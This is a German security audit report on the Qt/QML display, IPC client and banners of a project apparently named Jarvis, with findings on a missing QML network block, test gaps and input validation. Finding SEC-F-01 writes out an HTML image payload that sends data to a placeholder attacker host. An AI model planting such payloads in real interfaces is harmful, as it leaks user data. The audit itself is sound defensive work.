# Security-Audit-Bericht – Jarvis, TASK-032 (Anzeige: Fenster, Statusleiste, IPC-Client, Banner)

> Gate G8, Rolle R10. Keine sicherheitskritischen Details, die einen zugriffsbeschränkten Anhang erfordern.

**Datum:** 2026-12-18 · **Commit:** 57b23bf (Branch `task-032-anzeige`, Basis f7392c9) · **Version:** 0.0.1 · **Prüfer:** R10 (eigener Kontext)
**Scope:** `git diff f7392c9..task-032-anzeige` (src/jarvis/anzeige/*, QML, Tests, pyproject.toml), Vorgaben ARCH-004, REVIEW-2026-12-16-security-g2, docs/schemas/ipc-nachricht.schema.json
**Domänen-Checklisten:** process/domains/desktop/checklisten/security-checklist.md (sinngemäß für Qt/QML), process/domains/agent-system/profil.md

## Zusammenfassung

| Schweregrad | Anzahl | behoben | offen |
|---|---|---|---|
| kritisch | 0 | – | 0 |
| hoch | 0 | – | 0 |
| mittel | 1 | 0 | 1 |
| niedrig | 6 | 0 | 6 |

## Prüfungen
| Prüfung | Werkzeug / Methode | Ergebnis |
|---|---|---|
| Secret-Scan | `python3 -I ci/tools/secret_scan.py` im Worktree | rc=0, keine Funde |
| Abhängigkeiten (CVE) | `.venv/bin/python -m pip_audit` | PySide6 6.12.1 (+ Essentials/Addons/Pdf/WebEngine) ohne Funde; 12 Einträge nur für `pip 24.0` im venv (Werkzeug, s. SEC-F-07) |
| Tests | `QT_QPA_PLATFORM=offscreen pytest tests/test_anzeige_*.py` | 49 bestanden |
| Netzsperre QML (Probe) | Offscreen-Probe mit lokalem HTTP-Listener, PySide6 6.12.1 | ohne Factory: `Text` mit Standardformat (AutoText) und `<img src="http://127.0.0.1:…">` erzeugt echte GET-Anfragen; mit `QQmlNetworkAccessManagerFactory` (Python-Unterklasse) 0 Anfragen – Factory in PySide6 umsetzbar |
| Ausnahme im Slot (Probe) | Signal → Slot mit KeyError | Ausnahme wird gedruckt, Prozess läuft weiter |
| SAST / Muster | grep auf subprocess/os.system/eval/exec, RichText/AutoText/Loader/Image/onLinkActivated | kein Prozessaufruf, alle `Text` mit `Text.PlainText`, keine URL-Quellen, kein Link-Handler |
| Konfiguration | Fenster-Flags, QML-Ladepfad, Umgebungsvariablen | QML nur aus Paketpfad; Frameless + Vollbild; Schließen ignoriert; keine QT_*-Variablen gesetzt oder ausgewertet |
| Auth-/Autorisierungspfade (IPC) | Code-Review ipc_client.py, ipc/server.py, ipc/schema.py | Socket-Pfad aus `XDG_RUNTIME_DIR` mit lstat-Prüfung (Verzeichnis, eigene UID, 0700); Typ-Allowlist `AUSGEHEND` + JSON-Schema; Zeilengrenze 1 MiB; unbekannte Version trennt; Logs ohne Inhalt |
| Invarianten S1–S14 / A1–A9 | Review | keine Verletzung; Abweichung von ARCH-004 (Netzsperre) s. SEC-F-01 |
| Domänen-Checkliste desktop | sinngemäß | IPC-Eingaben validiert ✓, keine Navigation/Fensteröffnung ✓, CSP-Analogon (Netzsperre) fehlt → SEC-F-01, keine High/Critical-CVEs ✓ |

## Positiv festgestellt
- Fremde Inhalte (Meldungstext ≤ 300, Thema ≤ 60, Zugangsname ≤ 40 Zeichen laut Schema) erreichen QML nur über Python-Eigenschaften und werden ausschließlich in `Text` mit `textFormat: Text.PlainText` bzw. `Accessible.name` dargestellt. Kein RichText/Markdown, kein `onLinkActivated`, kein `Image`/`Loader`, keine bindbare URL-Senke.
- Farbschlüssel (`Tok.farbe[zustand.…]`) stammen aus festen Python-Tabellen, nicht aus Nachrichten; Schema-Enums (`dialogzustand`, `warnstufe`, `zugang`) decken alle Tabellenschlüssel ab – kein KeyError durch gültige Nachrichten.
- Client-seitige Peer-Prüfung fehlt, ist aber vertretbar: `socket_pfad()` verlangt ein `XDG_RUNTIME_DIR` mit eigener UID und 0700; nur dieselbe UID kann dort einen Socket anlegen.
- Anzeige ist eigener Prozess; Ausnahmen in Slots beenden ihn nicht; ein Absturz berührt den Kern nicht.
- `__main__.py` ruft nur `main()` auf; keine Pfade aus Eingaben, keine Prozessaufrufe. Logs enthalten keine Nachrichteninhalte und keine Geheimnisse.

## Befunde

### SEC-F-01 Netzsperre der QML-Engine fehlt (Abweichung von ARCH-004 und G2-Auflage)
- Kategorie: Defense in Depth / Datenabfluss (ARCH-004 Sicherheit, REVIEW-2026-12-16-security-g2 „Der Netzzugriff von QML ist gesperrt“)
- Schweregrad: mittel
- Beleg: `src/jarvis/anzeige/app.py:29-32` (`QQmlApplicationEngine()` ohne `setNetworkAccessManagerFactory`); ADR `docs/adr/ARCH-004-anzeige-fensterkonzept.md:56`; Ticket-Verlauf TASK-032 Z. 102 („Netzsperre … nicht umgesetzt“), keine DEC. Probe: ohne Factory lädt ein `Text` im Standardformat `<img src="http://…">` aus einer Kontexteigenschaft nach (2 GET-Anfragen am lokalen Listener).
- Beschreibung / Missbrauchsszenario: Heute nicht ausnutzbar, weil jede Textsenke `PlainText` setzt. Sobald ein `Text` ohne `textFormat` (Standard AutoText) oder mit RichText/StyledText fremde Inhalte zeigt – geplant für Langfassung/Verlauf (ARCH-004 Z. 55) –, kann Modell- oder Mailinhalt per `<img src="https://angreifer/…?daten">` Anfragen nach außen auslösen (Tracking, Abfluss über URL). Die Factory ist die einzige Sperre, die nicht von jeder einzelnen QML-Zeile abhängt.
- Empfehlung: Factory gemäß ADR einbauen (in PySide6 6.12.1 per Unterklasse von `QQmlNetworkAccessManagerFactory` nachweislich wirksam); Manager lehnt jede Anfrage ab (Fehlerantwort statt Umleitung). Optional `QQmlAbstractUrlInterceptor`, der nur `file:` unterhalb des Paket-QML-Verzeichnisses zulässt.
- Akzeptanzkriterium für den Fix: Test lädt in der echten Engine (aus `baue_fenster`) einen Text mit `<img src="http://127.0.0.1:<port>/x">` in RichText; ein lokaler Listener erhält 0 Verbindungen. Umsetzung spätestens vor bzw. im ersten Ticket, das RichText/Langfassung oder Verlauf anzeigt.
- Status: offen – Ticket anlegen (oder DEC, falls die Verschiebung bewusst entschieden wird)

### SEC-F-02 Quelltext-Test auf Netz-/Dateizugriff ist leicht umgehbar
- Kategorie: Testlücke
- Schweregrad: niedrig
- Beleg: `tests/test_anzeige_fenster.py:98-109` – reine Teilstring-Suche.
- Beschreibung: Nicht erkannt werden u. a. `Image{` / `Image` + Zeilenumbruch + `{`, `Qt.createComponent("http://…")`, `FontLoader`, `Text.StyledText` (unterstützt `<img>`/`<a>`), `source:`/`Qt.resolvedUrl`, und vor allem ein `Text` **ohne** `textFormat` (Standard AutoText → HTML-Interpretation inkl. Bildnachladen, s. Probe F-01).
- Empfehlung: Positivregel statt Sperrliste: jedes `Text {`-Element muss `textFormat: Text.PlainText` tragen (RichText nur in einer ausdrücklich erlaubten Datei); Sperrliste per Regex mit `\s*` und um `createComponent`, `FontLoader`, `StyledText`, `source\s*:` erweitern.
- Akzeptanzkriterium: Test schlägt für jede der genannten Varianten fehl (Negativbeispiele im Test).
- Status: offen (zusammen mit F-01)

### SEC-F-03 NaN/Infinity aus JSON werden angenommen
- Kategorie: Eingabevalidierung
- Schweregrad: niedrig
- Beleg: `src/jarvis/anzeige/ipc_client.py:122` (`json.loads` ohne `parse_constant`); `zustand.py:73` (`dauer_s`); Schema `meldung.dauer_s` nur `minimum: 0`.
- Beschreibung: `"dauer_s": Infinity` macht ein Banner dauerhaft (max. 5); `NaN`/`Infinity` in Kostenfeldern erscheinen als „nan $“/„inf $“. Nur ein Peer gleicher UID kann senden – geringe Auswirkung.
- Empfehlung: `json.loads(..., parse_constant=…)` wirft → Zeile verwerfen; im Schema `dauer_s` mit `maximum` begrenzen.
- Akzeptanzkriterium: Test mit `NaN`/`Infinity` in `dauer_s` und `heute_usd` → Nachricht verworfen.
- Status: offen

### SEC-F-04 Wiederverbindung ohne Backoff, Logflut
- Kategorie: Verfügbarkeit / Logging
- Schweregrad: niedrig
- Beleg: `ipc_client.py:43-45, 64-72, 129-132`
- Beschreibung: Bei unbekannter Version oder ungültigem `XDG_RUNTIME_DIR` wird jede Sekunde neu verbunden bzw. eine Warnung geschrieben (86 400 Zeilen/Tag).
- Empfehlung: Warnung nur bei Zustandswechsel loggen; nach Versionsfehler Backoff (z. B. bis 30 s).
- Akzeptanzkriterium: Test – 10 Fehlversuche erzeugen höchstens eine Warnung.
- Status: offen

### SEC-F-05 Tokens-Datei außerhalb des Pakets
- Kategorie: Ladepfad / Robustheit
- Schweregrad: niedrig
- Beleg: `src/jarvis/anzeige/tokens.py:9` (`parents[3] / "design" / "tokens.json"`)
- Beschreibung: Im installierten Zustand zeigt der Pfad außerhalb von `site-packages` (Absturz beim Start oder Laden einer fremden Datei an diesem Ort). Nur Entwicklungsbetrieb funktioniert wie gedacht.
- Empfehlung: Tokens als Paketdaten mitliefern (wie die Schemas, mit Gleichheitstest).
- Akzeptanzkriterium: Laden über `importlib.resources`; Test auf Gleichheit mit `design/tokens.json`.
- Status: offen

### SEC-F-06 PySide6-Metapaket bringt ungenutzte Module (WebEngine/Chromium, Pdf, Addons)
- Kategorie: Lieferkette / Angriffsfläche
- Schweregrad: niedrig
- Beleg: `pyproject.toml:20` `PySide6>=6.12,<7`; `pip show PySide6` → Requires PySide6_Addons, PySide6_Essentials, PySide6_Pdf, PySide6_WebEngine
- Beschreibung: Benötigt werden nur QtCore/Gui/Qml/Quick/Network (in `PySide6-Essentials`). WebEngine bringt Chromium mit eigenem CVE-Strom. pip-audit derzeit ohne Funde.
- Empfehlung: PO-Entscheidung, ob auf `PySide6-Essentials` umgestellt wird (Abhängigkeitsänderung = Mensch entscheidet).
- Akzeptanzkriterium: Anzeige-Tests grün mit nur `PySide6-Essentials` installiert.
- Status: offen (Entscheidung PO)

### SEC-F-07 pip 24.0 im Projekt-venv mit bekannten Schwachstellen
- Kategorie: Werkzeugkette (nicht Laufzeit)
- Schweregrad: niedrig
- Beleg: `.venv/bin/python -m pip_audit` → pip 24.0, 12 Einträge (u. a. PYSEC-2026-196, -2875, -3721; Fix ab 26.2)
- Beschreibung: Nicht Teil von TASK-032 und nicht in der Anwendung; betrifft Installationen in diesem venv.
- Empfehlung: `pip` im venv aktualisieren (Mensch).
- Akzeptanzkriterium: pip-audit des venv ohne Funde.
- Status: offen (außerhalb Ticket)

### Hinweise (ohne Schweregrad)
- Strg+C im Terminal beendet die Anzeige nicht zuverlässig (KeyboardInterrupt entsteht im 100-ms-Takt-Slot und wird von PySide verschluckt); SIGTERM wirkt. Für den Betrieb unkritisch.
- `QT_*`, `QML_IMPORT_PATH`, `QT_PLUGIN_PATH` werden von Qt ausgewertet; Kontrolle darüber hat nur dieselbe UID – kein eigener Befund.

## Ergebnis
**G8:** Go – keine kritischen oder hohen Befunde. Restrisiken: SEC-F-01 (mittel) mit SEC-F-02 als Ticket, verbindlich vor dem ersten Ticket mit RichText/Langfassung/Verlauf; SEC-F-03 bis F-05 als Ticket; SEC-F-06 und F-07 zur Entscheidung durch den PO.

URTEIL: G8 bestanden
